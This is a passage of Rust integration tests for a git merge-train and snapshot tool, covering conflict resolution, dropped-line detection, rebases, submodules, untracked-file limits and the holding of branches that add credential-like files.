        Ok(f) => panic!("finished: {f:?}"),
    }
    resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            picks,
            accept_drops: true,
            ..FinishOptions::default()
        },
    )
    .unwrap();
}

// R2-9. The untracked-file limit counts files, not directories: one big
//       untracked directory does not slip past it.
#[test]
fn the_untracked_limit_counts_files_inside_directories() {
    let t = seeded();
    let junk = t.path().join("junk");
    std::fs::create_dir_all(&junk).unwrap();
    for i in 0..5001 {
        std::fs::write(junk.join(format!("f{i}.txt")), "x\n").unwrap();
    }
    t.write("base.txt", "one\ntwo, edited\nthree\n");
    let s = snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap();
    let Snapshot::Saved {
        commit, left_out, ..
    } = s
    else {
        panic!("{s:?}");
    };
    assert!(
        left_out.iter().any(|l| l.contains("untracked")),
        "{left_out:?}"
    );
    let mut t = t;
    let files = t.git(&["ls-tree", "-r", "--name-only", commit.as_str()]);
    assert!(!files.contains("junk/"), "{files}");
    assert_eq!(
        t.show(commit.as_str(), "base.txt"),
        "one\ntwo, edited\nthree"
    );
}

// R2-10. Custom merge drivers mean "not line-mergeable" too; `union` and
//        `info/attributes` are honoured.
#[test]
fn custom_merge_drivers_and_info_attributes_are_honoured() {
    let setup = |attr: &str, in_info: bool| {
        let mut t = seeded();
        if in_info {
            std::fs::write(
                t.path().join(".git/info/attributes"),
                format!("*.dat {attr}\n"),
            )
            .unwrap();
        } else {
            t.write(".gitattributes", &format!("*.dat {attr}\n"));
        }
        t.write("deps.dat", "a 1\nb 1\nc 1\nd 1\ne 1\n");
        t.commit("dat");
        t.branch("br");
        t.write("deps.dat", "a 2\nb 1\nc 1\nd 1\ne 1\n");
        t.commit("br");
        t.checkout("main");
        t.write("deps.dat", "a 1\nb 1\nc 1\nd 1\ne 2\n");
        t.commit("main");
        let m = merge_tree(&t.repo(), &t.tip("main"), &t.tip("br"))
            .unwrap()
            .unwrap();
        (t, m)
    };
    for attr in ["merge=ours", "merge=lockfile-driver"] {
        let (_t, m) = setup(attr, false);
        assert!(!m.clean, "{attr}");
        assert_eq!(
            m.conflicts[0].kinds,
            vec![ConflictKind::Unmergeable],
            "{attr}"
        );
    }
    let (_t, m) = setup("merge=union", false);
    assert!(m.clean, "union merges cleanly when the line merge is clean");
    let (_t, m) = setup("-merge", true);
    assert!(!m.clean, "info/attributes -merge");
}

// R3-1. Whole-file picks (`ours`, `delete`) throw the target's version away:
//       nobody merged its lines by hand, so short lines, binary changes,
//       files both sides added and submodule moves all need the drop
//       accepted. Before, lines under 12 characters and anything that could
//       not be read as text went through silently, and a submodule pick
//       failed reading the gitlink as a blob.
fn whole_file_pick_needs_accept(t: &TestRepo, path: &str, pick: resolve::Pick) -> String {
    let repo = t.repo();
    match resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap() {
        Prepared::Job { .. } => {}
        other => panic!("{other:?}"),
    }
    let picks: std::collections::BTreeMap<String, resolve::Pick> = [(path.to_owned(), pick)].into();
    let refused = resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            picks: picks.clone(),
            ..FinishOptions::default()
        },
    );
    let msg = match refused {
        Err(e) => e.to_string(),
        Ok(f) => panic!("finished without --accept-drops: {f:?}"),
    };
    assert!(msg.contains("--accept-drops"), "{msg}");
    resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            picks,
            accept_drops: true,
            ..FinishOptions::default()
        },
    )
    .unwrap();
    msg
}

#[test]
fn deleting_a_file_the_target_gave_a_short_line_needs_the_drop_accepted() {
    let mut t = seeded();
    t.write("conf.ini", "port=80\n");
    t.commit("conf");
    t.branch("feat/c");
    t.rm("conf.ini");
    t.commit("branch deletes conf.ini");
    t.checkout("main");
    t.write("conf.ini", "port=80\ny=1\n");
    t.commit("main adds y=1");
    let msg = whole_file_pick_needs_accept(&t, "conf.ini", resolve::Pick::Delete);
    assert!(msg.contains("y=1"), "{msg}");
}

#[test]
fn picking_ours_over_a_binary_the_target_changed_needs_the_drop_accepted() {
    let mut t = seeded();
    t.write_bytes("logo.bin", b"\x00base");
    t.commit("logo");
    t.branch("feat/c");
    t.write_bytes("logo.bin", b"\x00branch");
    t.commit("branch logo");
    t.checkout("main");
    t.write_bytes("logo.bin", b"\x00main");
    t.commit("main logo");
    let msg = whole_file_pick_needs_accept(&t, "logo.bin", resolve::Pick::Ours);
    assert!(msg.contains("binary"), "{msg}");
}

#[test]
fn picking_ours_over_a_file_both_sides_added_needs_the_drop_accepted() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write("new.txt", "from the branch\n");
    t.commit("branch adds new.txt");
    t.checkout("main");
    t.write("new.txt", "kept=on-target\n");
    t.commit("main adds new.txt");
    let msg = whole_file_pick_needs_accept(&t, "new.txt", resolve::Pick::Ours);
    assert!(msg.contains("kept=on-target"), "{msg}");
}

#[test]
fn picking_ours_over_a_submodule_the_target_moved_needs_the_drop_accepted() {
    let mut t = seeded();
    let link = |t: &mut TestRepo, sha: &str, msg: &str| {
        t.git(&[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{sha},sub"),
        ]);
        t.git(&["commit", "-q", "-m", msg]);
    };
    link(&mut t, &"1".repeat(40), "sub at 1");
    t.branch("feat/c");
    link(&mut t, &"2".repeat(40), "branch moves sub");
    t.checkout("main");
    link(&mut t, &"3".repeat(40), "main moves sub");
    let msg = whole_file_pick_needs_accept(&t, "sub", resolve::Pick::Ours);
    assert!(msg.contains("submodule"), "{msg}");
}

// R3-2. A branch whose resolution lands in the same run is not reported as
//       still held: before, the report told the user to resolve it again.
#[test]
fn a_branch_whose_resolution_lands_is_not_reported_held() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write("base.txt", "one\ntwo, branch\nthree\n");
    t.commit("branch edits two");
    t.checkout("main");
    t.write("base.txt", "one\ntwo, main\nthree\n");
    t.commit("main edits two");
    let repo = t.repo();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(outcome(&r, "feat/c").needs_attention(), "{r:#?}");
    let Prepared::Job { job } =
        resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    std::fs::write(
        job.work_dir().join("base.txt"),
        "one\ntwo, both branch and main\nthree\n",
    )
    .unwrap();
    resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(matches!(r.target_move, TargetMove::Moved { .. }), "{r:#?}");
    assert_eq!(outcome(&r, "feat/c"), &Outcome::AlreadyMerged, "{r:#?}");
    assert!(
        !r.branches.iter().any(|b| b.outcome.needs_attention()),
        "{r:#?}"
    );
    let remaining_holds = Holds::load(&repo).unwrap().branches;
    assert!(remaining_holds.is_empty(), "{remaining_holds:?}");
}

// R3-3. A hold from an earlier run still needs a person (exit 1), while a
//       hold placed by hand is deliberate.
#[test]
fn a_hold_from_an_earlier_run_still_needs_attention() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write("base.txt", "one\ntwo, branch\nthree\n");
    t.commit("branch edits two");
    t.checkout("main");
    t.write("base.txt", "one\ntwo, main\nthree\n");
    t.commit("main edits two");
    t.branch("feat/manual");
    t.write("m.txt", "m\n");
    t.commit("manual");
    t.checkout("main");
    let repo = t.repo();
    Holds::hold(&repo, "feat/manual", "legal review").unwrap();
    run(&repo, &policy(), &opts()).unwrap();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/c"), Outcome::Skipped { .. }),
        "{r:#?}"
    );
    assert!(outcome(&r, "feat/c").needs_attention());
    assert!(!outcome(&r, "feat/manual").needs_attention(), "{r:#?}");
}

// R3-4. Staleness is how long the branch has lacked target work, not the
//       fork point's age: a branch made today from a target last touched
//       ten days ago is current. Before, it was held as a stale fork, and
//       neither suggested fix (merge the target in, release) got it out.
#[test]
fn a_new_branch_from_a_quiet_target_is_not_stale() {
    let mut t = TestRepo::new();
    t.clock = gitgo_merge::now() - 10 * 86_400;
    t.write("a.txt", "first line of the project\n");
    t.commit("old base");
    t.clock = gitgo_merge::now() - 60;
    t.branch("feat/today");
    t.write("b.txt", "work done today on this branch\n");
    t.commit("today's work");
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/today"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

// R3-5. Resolving a content conflict by hand keeps a mode change the target
//       made (a script made executable); before, the branch's mode won.
#[test]
fn a_hand_resolution_keeps_the_targets_exec_bit() {
    let mut t = seeded();
    t.write(
        "deploy.sh",
        "#!/bin/sh\necho \"deploy step one here\"\necho \"deploy step two here\"\n",
    );
    t.commit("deploy");
    t.branch("feat/c");
    t.write(
        "deploy.sh",
        "#!/bin/sh\necho \"deploy step one here\"\necho \"deploy step two BRANCH\"\n",
    );
    t.commit("branch edit");
    t.checkout("main");
    t.write(
        "deploy.sh",
        "#!/bin/sh\necho \"deploy step one here\"\necho \"deploy step two TARGET\"\n",
    );
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(
            t.path().join("deploy.sh"),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
    }
    t.commit("main edit + chmod +x");
    assert!(
        t.git(&["ls-tree", "main", "deploy.sh"])
            .starts_with("100755")
    );
    let repo = t.repo();
    let Prepared::Job { job } =
        resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    std::fs::write(
        job.work_dir().join("deploy.sh"),
        "#!/bin/sh\necho \"deploy step one here\"\necho \"deploy step two BRANCH\"\necho \"deploy step two TARGET\"\n",
    )
    .unwrap();
    let done = resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
    let entry = t.git(&["ls-tree", done.commit.as_str(), "deploy.sh"]);
    assert!(entry.starts_with("100755"), "{entry}");
}

// R3-6. Keeping one side of a hunk drops the other side's new line even
//       when the same text appears elsewhere in the file; before, the copy
//       elsewhere hid the drop until the train caught it, and resolving
//       again said "nothing to resolve". `redo` starts over.
#[test]
fn a_hunk_line_with_a_copy_elsewhere_is_still_a_drop_and_can_be_redone() {
    let mut t = seeded();
    t.write(
        "svc.rs",
        "fn create(req: Req) -> Res {\n    validate_request(&req)?;\n    store(req)\n}\nfn update(req: Req) -> Res {\n    store(req)\n}\n",
    );
    t.commit("svc");
    t.branch("feat/c");
    t.write(
        "svc.rs",
        "fn create(req: Req) -> Res {\n    validate_request(&req)?;\n    store_v2(req)\n}\nfn update(req: Req) -> Res {\n    store_v2(req)\n}\n",
    );
    t.commit("branch: store_v2");
    t.checkout("main");
    t.write(
        "svc.rs",
        "fn create(req: Req) -> Res {\n    validate_request(&req)?;\n    store(req)\n}\nfn update(req: Req) -> Res {\n    validate_request(&req)?;\n    store(req)\n}\n",
    );
    t.commit("main: validate in update");
    let repo = t.repo();
    let Prepared::Job { job } =
        resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    let mine = "fn create(req: Req) -> Res {\n    validate_request(&req)?;\n    store_v2(req)\n}\nfn update(req: Req) -> Res {\n    store_v2(req)\n}\n";
    std::fs::write(job.work_dir().join("svc.rs"), mine).unwrap();
    let e = resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap_err();
    assert!(e.to_string().contains("validate_request"), "{e}");
    // Accepted, then redone from the branch tip.
    resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            accept_drops: true,
            ..FinishOptions::default()
        },
    )
    .unwrap();
    let again = resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap();
    assert!(matches!(again, Prepared::Resolved { .. }), "{again:?}");
    let Prepared::Job { job } = resolve::redo(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    let both = "fn create(req: Req) -> Res {\n    validate_request(&req)?;\n    store_v2(req)\n}\nfn update(req: Req) -> Res {\n    validate_request(&req)?;\n    store_v2(req)\n}\n";
    std::fs::write(job.work_dir().join("svc.rs"), both).unwrap();
    let done = resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
    assert_eq!(
        t.show(done.commit.as_str(), "svc.rs")
            .matches("validate_request")
            .count(),
        2
    );
}

// R3-7. A file the snapshot leaves out for size is never hashed: before, a
//       big log rewritten every minute was written to the object store on
//       each snapshot and piled up as unreachable garbage.
#[test]
fn a_file_left_out_for_size_is_never_hashed() {
    let mut t = seeded();
    let big = "x".repeat(5000);
    t.write("big.log", &big);
    t.write("base.txt", "one\ntwo, edited\nthree\n");
    let opts = SnapshotOptions {
        max_file_bytes: 1000,
        ..SnapshotOptions::default()
    };
    let s = snapshot::take(&t.repo(), &opts).unwrap();
    let Snapshot::Saved { left_out, .. } = s else {
        panic!("{s:?}");
    };
    assert!(
        left_out.iter().any(|l| l.contains("big.log")),
        "{left_out:?}"
    );
    let oid = t.git(&["hash-object", "big.log"]);
    let exists = t.git_raw(&["cat-file", "-e", &oid]);
    assert!(
        !exists.status.success(),
        "big.log was hashed into the store"
    );
}

// R3-8. Too many untracked files leave out the directory that holds them,
//       not every untracked file: new source files next to a generated
//       tree are still saved.
#[test]
fn too_many_untracked_files_leave_out_only_their_directory() {
    let t = seeded();
    let gen_dir = t.path().join("src/generated");
    std::fs::create_dir_all(&gen_dir).unwrap();
    for i in 0..5001 {
        std::fs::write(gen_dir.join(format!("g{i}.rs")), "x\n").unwrap();
    }
    t.write("src/new_module.rs", "fn brand_new_module() {}\n");
    t.write("top.rs", "fn top() {}\n");
    let s = snapshot::take(&t.repo(), &SnapshotOptions::default()).unwrap();
    let Snapshot::Saved {
        commit, left_out, ..
    } = s
    else {
        panic!("{s:?}");
    };
    assert!(
        left_out.iter().any(|l| l.starts_with("src/generated/")),
        "{left_out:?}"
    );
    let mut t = t;
    let files = t.git(&["ls-tree", "-r", "--name-only", commit.as_str()]);
    assert!(files.contains("src/new_module.rs"), "{files}");
    assert!(files.contains("top.rs"), "{files}");
    assert!(!files.contains("src/generated/"), "{files}");
}

// R3-9. Work inside a checked-out submodule is saved too, to the
//       submodule's own snapshot refs; before, it was skipped and the
//       snapshot said "nothing new".
#[test]
fn work_inside_a_submodule_is_saved() {
    let mut lib = TestRepo::new();
    lib.write("lib.txt", "library code line one\n");
    lib.commit("lib");
    let mut t = seeded();
    let url = lib.path().to_string_lossy().into_owned();
    t.git(&[
        "-c",
        "protocol.file.allow=always",
        "submodule",
        "add",
        "-q",
        &url,
        "vendor/lib",
    ]);
    t.commit("add submodule");
    t.write(
        "vendor/lib/lib.txt",
        "library code line one\nhours of uncommitted work inside the submodule\n",
    );
    t.write(
        "vendor/lib/new.txt",
        "brand new file inside the submodule\n",
    );
    let results = snapshot::take_with_submodules(&t.repo(), &SnapshotOptions::default());
    let sub = t.path().join("vendor/lib");
    let (_, r) = results
        .iter()
        .find(|(d, _)| d.ends_with("vendor/lib"))
        .unwrap_or_else(|| panic!("no submodule snapshot: {results:?}"));
    let Ok(Snapshot::Saved { refname, .. }) = r else {
        panic!("{r:?}");
    };
    let out = Command::new("git")
        .current_dir(&sub)
        .args(["show", &format!("{refname}:new.txt")])
        .output()
        .unwrap();
    assert!(
        String::from_utf8_lossy(&out.stdout).contains("brand new file"),
        "{out:?}"
    );
}

// R3-10. The train does not move a checked-out target over a local file the
//        merge adds a tracked copy of: git would overwrite an ignored file,
//        and snapshots leave ignored files out.
#[test]
fn the_train_parks_rather_than_overwrite_an_ignored_local_file() {
    let mut t = seeded();
    t.write(".gitignore", "settings.local.json\n");
    t.commit("ignore local settings");
    t.branch("feat/c");
    t.write(
        "settings.local.json",
        "{\"template\": \"committed default\"}\n",
    );
    t.git(&["add", "-f", "settings.local.json"]);
    t.git(&["commit", "-q", "-m", "commit default settings"]);
    t.checkout("main");
    let local = "{\"notes\": \"hours of local tuning\"}\n";
    t.write("settings.local.json", local);
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match &r.target_move {
        TargetMove::Parked { why, .. } => {
            assert!(why.contains("settings.local.json"), "{why}");
        }
        other => panic!("{other:?}"),
    }
    assert_eq!(t.read("settings.local.json"), local);
}

// R3-11. A landed resolution keeps the target's first-parent history its
//        own: the resolution commit has the target as first parent.
#[test]
fn a_landed_resolution_keeps_the_targets_first_parent_history() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write("base.txt", "one\ntwo, branch\nthree\n");
    t.commit("feat: edit");
    t.checkout("main");
    t.write("base.txt", "one\ntwo, main\nthree\n");
    let main_edit = t.commit("main: edit");
    let repo = t.repo();
    let Prepared::Job { job } =
        resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    std::fs::write(
        job.work_dir().join("base.txt"),
        "one\ntwo, both branch and main\nthree\n",
    )
    .unwrap();
    resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(matches!(r.target_move, TargetMove::Moved { .. }), "{r:#?}");
    let first_parent = t.git(&["rev-list", "--first-parent", "main"]);
    assert!(first_parent.contains(main_edit.as_str()), "{first_parent}");
}

// R3-12. A file on one side and a directory on the other cannot be settled
//        by a pick: git's stand-in name (`conf~<id>`) landed on the target
//        before. Finishing refuses and says what to do.
#[test]
fn a_file_directory_conflict_is_not_settled_by_a_pick() {
    let mut t = seeded();
    t.branch("feat/c");
    t.write("conf/app.yml", "branch puts a file inside conf dir\n");
    t.commit("branch: conf/");
    t.checkout("main");
    t.write("conf", "target makes conf a plain file with settings\n");
    t.commit("main: conf file");
    let repo = t.repo();
    let Prepared::Job { job } =
        resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    let picks: std::collections::BTreeMap<String, resolve::Pick> = job
        .conflicts
        .iter()
        .map(|c| (c.path.clone(), resolve::Pick::Theirs))
        .collect();
    let e = resolve::finish(
        &repo,
        &policy(),
        "feat/c",
        &FinishOptions {
            picks,
            accept_drops: true,
            ..FinishOptions::default()
        },
    )
    .unwrap_err();
    let msg = e.to_string();
    assert!(msg.contains("`conf` is a file on one side"), "{msg}");
    assert!(!msg.contains("`conf~"), "{msg}");
}

const CFG: &str =
    "pub const DEFAULTS: Config = Config {\n    name: \"service\",\n    retries: 3,\n};\n";
const CFG_BRANCH: &str = "pub const DEFAULTS: Config = Config {\n    name: \"service\",\n    retries: 3,\n    request_timeout_ms: 5000,\n};\n";
const CFG_MAIN: &str = "pub const DEFAULTS: Config = Config {\n    name: \"service\",\n    retries: 3,\n    timeout_ms: 5000,\n};\n";

/// `cfg.rs` on main, `feat/c` adding one line and main another at the same
/// place.
fn timeout_fork() -> TestRepo {
    let mut t = seeded();
    t.write("cfg.rs", CFG);
    t.commit("cfg");
    t.branch("feat/c");
    t.write("cfg.rs", CFG_BRANCH);
    t.commit("branch: request timeout");
    t.checkout("main");
    t.write("cfg.rs", CFG_MAIN);
    t.commit("main: overall timeout");
    t
}

// R4-1. Keeping a side's longer line that contains the target's line
//       (`request_timeout_ms: 5000,` over `timeout_ms: 5000,`) keeps
//       nothing of the target's: finishing refuses.
#[test]
fn a_longer_line_containing_the_targets_line_does_not_keep_it() {
    let t = timeout_fork();
    let repo = t.repo();
    let Prepared::Job { job } =
        resolve::prepare(&repo, &policy(), "feat/c", "test", false).unwrap()
    else {
        panic!("expected a job");
    };
    std::fs::write(job.work_dir().join("cfg.rs"), CFG_BRANCH).unwrap();
    let e = resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap_err();
    assert!(e.to_string().contains("timeout_ms: 5000,"), "{e}");
    // Both kept: fine.
    std::fs::write(
        job.work_dir().join("cfg.rs"),
        CFG_BRANCH.replace("    request", "    timeout_ms: 5000,\n    request"),
    )
    .unwrap();
    resolve::finish(&repo, &policy(), "feat/c", &FinishOptions::default()).unwrap();
}

// R4-2. The same drop made in a merge on the branch is held by the train:
//       the target's line inside a longer line is not a copy of it.
#[test]
fn the_train_holds_a_merge_that_keeps_only_a_longer_look_alike_line() {
    let mut t = timeout_fork();
    t.checkout("feat/c");
    assert!(
        !t.git_raw(&["merge", "-q", "main"]).status.success(),
        "precondition: conflict"
    );
    t.write("cfg.rs", CFG_BRANCH);
    t.git(&["add", "cfg.rs"]);
    t.git(&["commit", "-q", "--no-edit"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/c") {
        Outcome::Held { reason } => assert!(reason.starts_with("drops "), "{reason}"),
        other => panic!("{other:?}"),
    }
}

// R4-3. A file too big for the drop check is never skipped silently: the
//       branch is held, naming it.
#[test]
fn a_file_too_big_for_the_drop_check_holds_the_branch() {
    let mut t = seeded();
    let mut big = String::with_capacity(66 << 20);
    let mut i = 0u64;
    while big.len() < (65 << 20) {
        use std::fmt::Write as _;
        let _ = writeln!(
            big,
            "INSERT INTO seed VALUES ({i}, 'row number {i} of the seed data');"
        );
        i += 1;
    }
    t.write("seed.sql", &big);
    t.commit("seed");
    t.branch("feat/b");
    t.write("b.txt", "branch work\n");
    t.commit("branch work");
    t.checkout("main");
    big.push_str("INSERT INTO seed VALUES (-1, 'critical admin row added on main');\n");
    t.write("seed.sql", &big);
    t.commit("main: admin row");
    drop(big);
    t.checkout("feat/b");
    t.git(&["merge", "-q", "--no-edit", "main"]);
    t.git(&["checkout", "HEAD^1", "--", "seed.sql"]);
    t.git(&["commit", "-q", "--amend", "--no-edit"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    // The gate reaches it first: a file over its size limit is not scanned,
    // so the branch waits, naming it (before, the drop check held it as
    // UNCHECKED). Either way it is never merged.
    match outcome(&r, "feat/b") {
        Outcome::Deferred { reason } => {
            assert!(reason.starts_with("not checked: not_scanned"), "{reason}");
            assert!(reason.contains("seed.sql"), "{reason}");
        }
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with(gitgo_merge::train::UNCHECKED),
                "{reason}"
            );
            assert!(reason.contains("seed.sql"), "{reason}");
        }
        other => panic!("{other:?}"),
    }
}

// R4-4. "Nothing new" still says what is left out, and an untracked `.env`
//       or `node_modules` the repository does not ignore is named.
#[test]
fn a_snapshot_names_what_it_leaves_out_even_when_nothing_is_new() {
    let mut t = seeded();
    t.write(".env", "API_TOKEN=local\n");
    t.write("node_modules/x/index.js", "module.exports = 1;\n");
    t.write("notes.txt", "work\n");
    let repo = t.repo();
    let left = |s: &Snapshot| match s {
        Snapshot::Saved { left_out, .. } | Snapshot::Unchanged { left_out, .. } => {
            left_out.join("; ")
        }
    };
    let first = snapshot::take(&repo, &SnapshotOptions::default()).unwrap();
    assert!(matches!(first, Snapshot::Saved { .. }), "{first:?}");
    let again = snapshot::take(&repo, &SnapshotOptions::default()).unwrap();
    assert!(matches!(again, Snapshot::Unchanged { .. }), "{again:?}");
    for s in [&first, &again] {
        let l = left(s);
        assert!(l.contains(".env (credential-like; untracked"), "{l}");
        assert!(l.contains("node_modules/ (node_modules)"), "{l}");
    }
    // Ignored by the repository: nothing to say.
    t.write(".gitignore", ".env\nnode_modules/\n");
    t.commit("ignore");
    let s = snapshot::take(&repo, &SnapshotOptions::default()).unwrap();
    assert_eq!(left(&s), "", "{s:?}");
}

// R4-5. A credential-like file or node_modules path the target already
//       tracks was accepted there: a branch editing it is not held (it
//       could never land otherwise). A new one still is.
#[test]
fn editing_a_file_the_target_already_tracks_is_not_a_new_exposure() {
    let mut t = seeded();
    t.write(
        "fixtures/test-only.pem",
        "-----BEGIN TEST FIXTURE-----\nAAAA\n",
    );
    t.write("web/node_modules/pad/index.js", "module.exports = 1;\n");
    t.commit("main: vendored fixture + module");
    t.branch("feat/edit");
    t.write("web/node_modules/pad/index.js", "module.exports = 2;\n");
    t.commit("branch: edit vendored module");
    t.checkout("main");
    // Build AL R3-6: editing a tracked credential-like file is held just like
    // adding a new one, while editing tracked `node_modules` still merges.
    t.branch("feat/edit-secret");
    t.write(
        "fixtures/test-only.pem",
        "-----BEGIN TEST FIXTURE-----\nBBBB\n",
    );
    t.commit("branch: edit tracked pem");
    t.checkout("main");
    t.branch("feat/new");
    t.write("deploy/server.pem", "-----BEGIN TEST FIXTURE-----\nCCCC\n");
    t.commit("branch: new key file");
    t.checkout("main");
    t.write("m.txt", "main moved\n");
    t.commit("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/edit"), Outcome::Merged { .. }),
        "{r:#?}"
    );
    match outcome(&r, "feat/edit-secret") {
        Outcome::Held { reason } => assert!(reason.contains("secret_path"), "{reason}"),
        other => panic!("{other:?}"),
    }
    match outcome(&r, "feat/new") {
        Outcome::Held { reason } => assert!(reason.contains("secret_path"), "{reason}"),
        other => panic!("{other:?}"),
    }
}

// M-M5. The same rebase in Python, where indentation is part of a line's
//       key: the rebased commit's removal is matched as written, so the
//       drop is not excused.
#[test]
fn a_rebase_that_drops_the_targets_indented_line_is_held() {
    const PY: &str = "DEFAULTS = dict(\n    name=\"service\",\n    retries=3,\n)\n";
    const PY_BRANCH: &str = "DEFAULTS = dict(\n    name=\"service\",\n    retries=3,\n    request_timeout_ms=5000,\n)\n";
    const PY_MAIN: &str =
        "DEFAULTS = dict(\n    name=\"service\",\n    retries=3,\n    timeout_ms=5000,\n)\n";
    let mut t = seeded();
    t.write("cfg.py", PY);
    t.commit("cfg");
    t.branch("feat/r");
    t.write("cfg.py", PY_BRANCH);
    t.git(&["add", "-A"]);
    let written = t.clock - 3600;
    t.git(&[
        "commit",
        "-q",
        &format!("--date=@{written} +0000"),
        "-m",
        "branch: request timeout",
    ]);
    t.checkout("main");
    t.write("cfg.py", PY_MAIN);
    t.commit("main: overall timeout");
    t.checkout("feat/r");
    assert!(
        !t.git_raw(&["rebase", "-q", "main"]).status.success(),
        "precondition: conflict"
    );
    t.write("cfg.py", PY_BRANCH);
    t.git(&["add", "cfg.py"]);
    t.git(&["-c", "core.editor=true", "rebase", "--continue"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("cfg.py"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
}

// R4-6. A rebase that settles a conflict by dropping the target's line lands
//       no merge commit, yet loses work: the rebased commit (written before
//       the target had the line) removes it. The train holds it.
#[test]
fn a_rebase_that_drops_the_targets_line_is_held() {
    let mut t = seeded();
    t.write("cfg.rs", CFG);
    t.commit("cfg");
    t.branch("feat/r");
    t.write("cfg.rs", CFG_BRANCH);
    t.git(&["add", "-A"]);
    // An hour before the test clock (which dates the commits): written
    // well before the rebase committed it again.
    let written = t.clock - 3600;
    t.git(&[
        "commit",
        "-q",
        &format!("--date=@{written} +0000"),
        "-m",
        "branch: request timeout",
    ]);
    t.checkout("main");
    t.write("cfg.rs", CFG_MAIN);
    t.commit("main: overall timeout");
    t.checkout("feat/r");
    assert!(
        !t.git_raw(&["rebase", "-q", "main"]).status.success(),
        "precondition: conflict"
    );
    t.write("cfg.rs", CFG_BRANCH);
    t.git(&["add", "cfg.rs"]);
    t.git(&["-c", "core.editor=true", "rebase", "--continue"]);
    t.checkout("main");
    let r = run(&t.repo(), &policy(), &opts()).unwrap();
    match outcome(&r, "feat/r") {
        Outcome::Held { reason } => {
            assert!(
                reason.starts_with("drops ") && reason.contains("cfg.rs"),
                "{reason}"
            );
        }
        other => panic!("{other:?}"),
    }
    // A fresh commit that removes the line on purpose is the branch's call.
    let mut t2 = timeout_fork();
    t2.checkout("feat/c");
    t2.git(&["rebase", "-q", "-X", "ours", "main"]);
    t2.write("cfg.rs", CFG_BRANCH);
    t2.commit("branch: drop main's timeout on purpose");
    t2.checkout("main");
    let r = run(&t2.repo(), &policy(), &opts()).unwrap();
    assert!(
        matches!(outcome(&r, "feat/c"), Outcome::Merged { .. }),
        "{r:#?}"
    );
}

const APP: &str = "def handler(req):\n    validate(req)\n    return process(req)\n\n# log\n";
const APP_BRANCH: &str = "def handler(req):\n    validate(req)\n    return process_v2(req)\n";
const APP_MAIN: &str =
    "def handler(req):\n    validate(req)\n    check_auth(req)\n    return process(req)\n";

/// `feat/r` rewrites `handler` an hour back; `main` then adds `check_auth`
/// and makes `later` more commits to `app.py` (its last line). The branch
/// is rebased with `flags`, the conflict settled with the branch's side,
/// which drops `check_auth`.
fn rebased_over(later: usize, flags: &[&str]) -> TestRepo {
    let mut t = seeded();
    t.write("app.py", APP);
    t.commit("app");
    t.branch("feat/r");
    t.write("app.py", &format!("{APP_BRANCH}\n# log\n"));
    t.git(&["add", "-A"]);
    let written = t.clock - 3600;
    t.git(&[
        "commit",
        "-q",
        &format!("--date=@{written} +0000"),
        "-m",
        "branch: v2",
    ]);
    t.checkout("main");
    t.write("app.py", &format!("{APP_MAIN}\n# log\n"));
    t.commit("main: auth");
    if later > 0 {
        // Many commits at once: a fast-import stream, each changing the
        // last line.
        let parent = t.git(&["rev-parse", "HEAD"]);
        let mut stream = String::new();
        for i in 1..=later {
            let body = format!("{APP_MAIN}\n# log {i}\n");
            let from = if i == 1 {
                format!("from {parent}\n")
            } else {
                String::new()
            };
            let message = format!("log {i}");
            std::fmt::Write::write_fmt(
                &mut stream,
                format_args!(
                "commit refs/heads/main\ncommitter T <t@example.com> {} +0000\ndata {}\n{message}\n{from}M 100644 inline app.py\ndata {}\n{body}\n",
                t.clock + i64::try_from(i).unwrap(),
                message.len(),
                body.len()
            ),
            )
            .unwrap();
        }
        t.clock += i64::try_from(later).unwrap() + 60;
        let mut child = std::process::Command::new("git")
            .args(["fast-import", "--quiet", "--force"])
